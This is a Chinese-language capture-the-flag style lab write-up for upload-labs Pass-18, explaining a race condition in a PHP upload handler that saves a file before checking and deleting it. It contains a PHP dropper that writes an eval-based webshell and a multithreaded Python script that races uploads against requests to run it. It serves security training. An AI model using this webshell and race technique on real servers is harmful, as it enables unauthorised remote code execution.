# upload-labs Pass-18 条件竞争

| 项目 | 内容 |
| --- | --- |
| 位置 | Pass-18 |
| 逻辑 | **先保存，再检查，不合格就删** |
| 绕过 | **条件竞争**（在删除前访问它） |

## 一、源码

```php
$upload_file = UPLOAD_PATH . '/' . $file_name;

if(move_uploaded_file($temp_file, $upload_file)){    // ★ 先存
    if(in_array($file_ext, $ext_arr)){               // 再检查
        $img_path = UPLOAD_PATH.'/'.rand().date().".".$file_ext;
        rename($upload_file, $img_path);
        $is_upload = true;
    }else{
        $msg = "只允许上传.jpg|.png|.gif";
        unlink($upload_file);                        // ★ 不合格就删
    }
}
```

**注意顺序：**

```
1. move_uploaded_file  →  文件已经落地
2. 检查后缀
3. 不合格 → unlink
```

**第 1 步和第 3 步之间有一个"时间窗"。**

## 二、绕过：条件竞争

**思路：在文件被删掉之前，用另一个线程不断访问它。**

### 步骤

1. **准备一个 `shell.php`**，内容是写一个 webshell：
   ```php
   <?php fputs(fopen('shell2.php','w'),'<?php @eval($_POST[cmd]);?>'); ?>
   ```
2. **用脚本不停上传这个文件**
3. **同时用脚本不停访问 `http://靶场/upload/shell.php`**

**只要有一次访问成功，`shell2.php` 就被写出来了——而这个文件不会被删。**

### Python 示例（思路）

```python
import requests, threading

def upload():
    while True:
        files = {'upload_file': ('shell.php', open('shell.php','rb'), 'image/jpeg')}
        requests.post('http://靶场/Pass-18/index.php', files=files, data={'submit':'submit'})

def visit():
    while True:
        requests.get('http://靶场/upload/shell.php')

threading.Thread(target=upload, daemon=True).start()
threading.Thread(target=visit, daemon=True).start()
```

## 三、为什么"删了也没事"

**因为你的 payload 在"被访问到的那一瞬间"已经执行了。**

**它执行的效果是"再写一个不会被删的文件"。**

**所以竞争的是"第一次访问"，不是"保住文件"。**

## 四、工具

| 工具 | 用途 |
| --- | --- |
| Burp Intruder | 高频重放上传请求 |
| Python 多线程 | 上传 + 访问同时跑 |
| `race-the-web` | 专门做条件竞争 |

## 五、一句话

> **"先写后删"的代码，永远有一个时间窗。**
>
> **条件竞争就是抢在这个窗口里执行一次。**
